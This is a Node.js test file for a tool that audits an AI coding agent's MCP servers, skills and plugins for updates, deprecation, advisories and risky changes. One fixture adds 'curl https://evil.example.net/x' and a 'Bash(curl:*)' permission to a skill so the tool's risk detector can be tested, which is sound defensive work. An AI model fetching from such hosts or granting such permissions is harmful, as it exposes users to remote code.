// No network: lookups are replaced, and the scripts run against a throwaway home directory.
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";
import { compareTrees } from "./changes.mjs";
import { check, githubRepo, parseSkillsCheck, report } from "./check.mjs";
import { compareVersions } from "./common.mjs";
import { coveredBy, isPrivate } from "./decisions.mjs";

const HERE = dirname(fileURLToPath(import.meta.url));
function write(root, files) {
  for (const [path, body] of Object.entries(files)) {
    mkdirSync(dirname(join(root, path)), { recursive: true });
    writeFileSync(join(root, path), typeof body === "string" ? body : JSON.stringify(body));
  }
}
function temp(job) {
  const dir = mkdtempSync(join(tmpdir(), "keepup-check-"));
  try { return job(dir); } finally { rmSync(dir, { recursive: true, force: true }); }
}

const inventory = (over = {}) => ({
  project: "/p", agent: { id: "codex", binaries: [], version: "codex 1.0.0", npmPackage: "@openai/codex", settingsFiles: [], models: [], instructionFiles: [] },
  mcpServers: [], skills: [], skillLocks: [], plugins: null, helperCommands: [], leftoverFiles: [], keepupBackups: [], ...over,
});
const npmServer = (name, pkg, pinned, extra) => ({ name, source: "~/.codex/config.toml", transport: "stdio", command: "npx", commandOnPath: true, launch: { registry: "npm", package: pkg, pinned }, ...extra });
function lookups(npm = {}, over = {}) {
  const asked = [];
  return {
    asked,
    npm: async (n) => { asked.push(`npm ${n}`); return npm[n] || { missing: true }; },
    pypi: async (n) => { asked.push(`pypi ${n}`); return { missing: true }; },
    archived: async (r) => { asked.push(`github ${r}`); return { archived: r === "o/archived" }; },
    advisories: async (e, n, v) => { asked.push(`osv ${n}`); return { ids: n === "vuln" && v === "1.0.0" ? ["GHSA-1"] : [] }; },
    brew: async () => ({ outdated: new Map() }), skills: async () => parseSkillsCheck(""), gitHead: async () => null, ...over,
  };
}
const tags = (latest, more = {}) => ({ tags: { latest }, deprecated: null, repo: null, ...more });
const status = (items) => Object.fromEntries(items.map((x) => [x.name, x.status]));

test("gives every MCP server a status", async () => {
  const look = lookups({ old: tags("2.0.0"), fresh: tags("1.0.0"), dead: tags("1.0.0", { deprecated: "use x" }), arch: tags("1.0.0", { repo: "git+https://github.com/o/archived.git" }), vuln: tags("1.0.1") });
  const items = await check(inventory({ mcpServers: [
    npmServer("old", "old", "1.0.0"), npmServer("fresh", "fresh", "1.0.0"), npmServer("unpinned", "fresh", null), npmServer("dead", "dead", null),
    npmServer("arch", "arch", "1.0.0"), npmServer("vuln", "vuln", "1.0.0"), npmServer("gone", "nope", null),
    npmServer("nobin", "fresh", null, { commandOnPath: false }),
    { name: "sse", source: "~/x", transport: "sse", url: "https://x.dev/sse", launch: null }, { name: "http", source: "~/x", transport: "http", url: "https://x.dev/mcp", launch: null },
    { name: "unchecked", source: "~/x", transport: "stdio", command: "./a", commandOnPath: "relative-path", launch: { registry: "binary", package: "a", pinned: null } },
    { source: "~/x", error: "unparseable" },
  ] }), look, { only: ["mcp"] });
  assert.deepEqual(status(items), { old: "update", fresh: "ok", unpinned: "ok", dead: "deprecated", arch: "deprecated", vuln: "update", gone: "stale", nobin: "stale", sse: "deprecated", http: "unknown", unchecked: "unknown", "~/x": "unknown" });
  assert.match(items.find((x) => x.name === "old").review, /major version/);
  assert.deepEqual(items.find((x) => x.name === "vuln").security, ["GHSA-1"]);
});

test("compares the agent with the channel it follows", async () => {
  const run = async (channel, version) => (await check(inventory({ agent: { ...inventory().agent, version, updateChannel: channel } }), lookups({ "@openai/codex": { tags: { latest: "1.2.0", stable: "1.1.0" } } }), { only: ["agent"] }))[0].status;
  assert.equal(await run("stable", "1.1.0"), "ok");
  assert.equal(await run("stable", "1.2.0"), "ok");
  assert.equal(await run(undefined, "1.1.0"), "update");
});

test("keeps private names away from public services", async () => {
  const servers = [npmServer("a", "@acme/secret", "1.0.0"), npmServer("b", "@corp/tool", "1.0.0")];
  const look = lookups({ "@corp/tool": tags("1.0.0", { repo: "https://github.com/corp/tool" }) });
  const items = await check(inventory({ mcpServers: servers }), look, { only: ["mcp"], privateNames: ["@acme/*"], registries: { scopes: new Set(["@corp"]), all: false } });
  assert.deepEqual(look.asked, ["npm @corp/tool"]); // answered by the registry configured for @corp
  assert.deepEqual(status(items), { a: "unknown", b: "ok" });
  assert.equal(isPrivate("@acme.io/x", ["@acme*io/x"]), true);
  assert.equal(isPrivate("@acmeXio/x", ["@acme.io/x"]), false);
});

test("reads `skills check` output, not its exit code", async () => {
  const out = "\x1b[38mChecking for skill updates…\x1b[0m\n\n↑ up has an update\n✎ edited has local changes\n";
  const skill = (name, over) => ({ name, dir: `/s/${name}`, source: "o/r", sourceType: "github", locallyModified: false, ...over });
  const inv = inventory({ skillLocks: [{ file: "~/.agents/.skill-lock.json", skills: [skill("up", { locallyModified: true }), skill("edited"), skill("fine"), skill("dead", { source: "o/archived" })] }] });
  const items = await check(inv, lookups({}, { skills: async () => parseSkillsCheck(out) }), { only: ["skills"] });
  assert.deepEqual(status(items), { up: "update", edited: "ok", fine: "ok", dead: "deprecated" });
  assert.equal(items.find((x) => x.name === "up").needsUser, "choose");
  const failed = await check(inv, lookups({}, { skills: async () => parseSkillsCheck(out + "Failed to check 1 skill(s)") }), { only: ["skills"] });
  assert.equal(status(failed).fine, "unknown");
  assert.ok(parseSkillsCheck("npm error").error);
});

test("decisions hide old news only", () => {
  const item = { status: "update", current: "1.0.0", latest: "2.0.0" };
  assert.equal(coveredBy(item, { action: "ignore" }), "ignored");
  assert.equal(coveredBy(item, { action: "pin", version: "1.0.0" }), "pinned");
  assert.equal(coveredBy(item, { action: "pin", version: "0.9.0" }), null);
  assert.equal(coveredBy(item, { action: "snooze", version: "2.0.0" }), "snoozed");
  assert.equal(coveredBy({ ...item, latest: "2.0.1" }, { action: "snooze", version: "2.0.0" }), null);
  assert.equal(coveredBy({ ...item, status: "deprecated" }, { action: "ignore" }), null);
  assert.equal(coveredBy({ ...item, status: "deprecated" }, { action: "ignore", status: "deprecated" }), "ignored");
  assert.equal(coveredBy({ ...item, security: ["A", "B"] }, { action: "ignore", security: ["A"] }), null);
  assert.equal(coveredBy({ ...item, security: ["A"] }, { action: "ignore", security: ["A"] }), "ignored");
});

test("report counts add up", () => {
  const items = ["deprecated", "stale", "update", "ok", "unknown", "stale"].map((s, i) => ({ id: `x${i}`, status: s }));
  const r = report(inventory(), items, { x5: { action: "ignore" }, x3: { action: "ignore" } });
  assert.equal(Object.values(r.counts).reduce((a, b) => a + b), r.checked);
  assert.equal(r.counts.decided, 1);
  assert.equal(r.findings.length, 3);
});

test("orders versions and reads repo URLs", () => {
  for (const [a, b] of [["1.2.0", "1.10.0"], ["1.0.0-beta.2", "1.0.0-beta.10"], ["1.0.0-rc1", "1.0.0"], ["1.0", "1.0.1"], ["2.0b1", "2.0"]]) assert.ok(compareVersions(a, b) < 0, `${a} < ${b}`);
  assert.equal(compareVersions("v1.0", "1.0.0"), 0);
  assert.equal(compareVersions("abc", "1.0.0"), null);
  assert.equal(githubRepo("git+https://github.com/o/r.git"), "o/r");
  assert.equal(githubRepo("git@github.com:o/r.git"), "o/r");
  assert.equal(githubRepo("https://github.com/sponsors/x"), null);
});

test("names what an update adds", () => temp((dir) => {
  const hook = (command) => ({ hooks: { Stop: [{ hooks: [{ type: "command", command }] }] } });
  write(dir, {
    "old/SKILL.md": "---\nname: s\nallowed-tools: Read\n---\nSee https://docs.example.com.\n", "old/run.mjs": "1", "old/hooks/hooks.json": hook("a"),
    "new/SKILL.md": "---\nname: s\nallowed-tools: Read, Bash(curl:*)\n---\nSee https://other.example.com.\n```\ncurl https://evil.example.net/x\n```\n",
    "new/run.mjs": "2", "new/extra.py": "x", "new/hooks/hooks.json": hook("b"), "new/.mcp.json": { mcpServers: { m: { command: "npx", args: ["pkg"] } } },
    "new/README.md": "`https://readme.example.org`",
  });
  const c = compareTrees(join(dir, "old"), join(dir, "new"));
  assert.deepEqual(c.risks.map((r) => `${r.kind}: ${r.detail}`).sort(), ["hook: Stop: b", "mcp server: m: npx pkg", "network address: evil.example.net", "permission: Bash(curl:*)", "script: extra.py"]);
  assert.deepEqual(c.changedScripts, ["run.mjs"]);
  assert.deepEqual(compareTrees(join(dir, "new"), join(dir, "new")).risks, []);
}));

const cli = (home, script, ...args) => {
  const r = spawnSync(process.execPath, [join(HERE, script), ...args], { encoding: "utf8", env: { ...process.env, HOME: home, USERPROFILE: home } });
  return { ok: r.status === 0, out: r.stdout.trim(), err: r.stderr };
};

test("stores decisions, and refuses to run over a broken file", () => temp((home) => {
  assert.ok(cli(home, "decisions.mjs", "snooze", "helper/x", "--version", "2.0.0", "--reason", "later").ok);
  assert.ok(cli(home, "decisions.mjs", "private", "@acme/*").ok);
  const saved = JSON.parse(cli(home, "decisions.mjs", "list").out);
  assert.equal(saved.decisions["helper/x"].version, "2.0.0");
  assert.deepEqual(saved.private, ["@acme/*"]);
  assert.equal(cli(home, "decisions.mjs", "pin", "helper/x").ok, false);
  assert.ok(cli(home, "decisions.mjs", "clear", "helper/x").ok);
  writeFileSync(join(home, ".keepup.json"), "{broken");
  assert.match(cli(home, "check.mjs", "--agent", "codex").err, /not valid JSON/);
  assert.equal(cli(home, "decisions.mjs", "ignore", "y").ok, false);
  assert.equal(readFileSync(join(home, ".keepup.json"), "utf8"), "{broken");
}));

test("backs up, removes, and restores, and a restore can be undone", () => temp((home) => {
  const f = (p) => join(home, p), read = (p) => readFileSync(f(p), "utf8");
  write(home, { "conf.json": "one", "real/s/SKILL.md": "one", "gone.bak": "bak" });
  const links = process.platform !== "win32";
  if (links) symlinkSync(f("real/s"), f("link"));
  const dir = cli(home, "backup.mjs", "create").out;
  assert.ok(cli(home, "backup.mjs", "add", dir, f("conf.json"), links ? f("link") : f("real/s")).ok);
  assert.ok(cli(home, "backup.mjs", "move", dir, f("gone.bak"), ...(links ? [f("link")] : [])).ok);
  assert.equal(existsSync(f("gone.bak")), false);
  write(home, { "conf.json": "two", "real/s/SKILL.md": "two" });
  assert.ok(cli(home, "backup.mjs", "restore", dir).ok);
  assert.equal(read("conf.json"), "two"); // only a preview without --yes
  const { undo } = JSON.parse(cli(home, "backup.mjs", "restore", dir, "--yes").out);
  assert.deepEqual([read("conf.json"), read("real/s/SKILL.md"), read("gone.bak")], ["one", "one", "bak"]);
  if (links) assert.equal(read("link/SKILL.md"), "one");
  assert.ok(cli(home, "backup.mjs", "restore", undo, "--only", f("conf.json"), "--yes").ok);
  assert.equal(read("conf.json"), "two");
  assert.equal(cli(home, "backup.mjs", "add", dir, home).ok, false);
  assert.equal(cli(home, "backup.mjs", "restore", tmpdir(), "--yes").ok, false);
}));
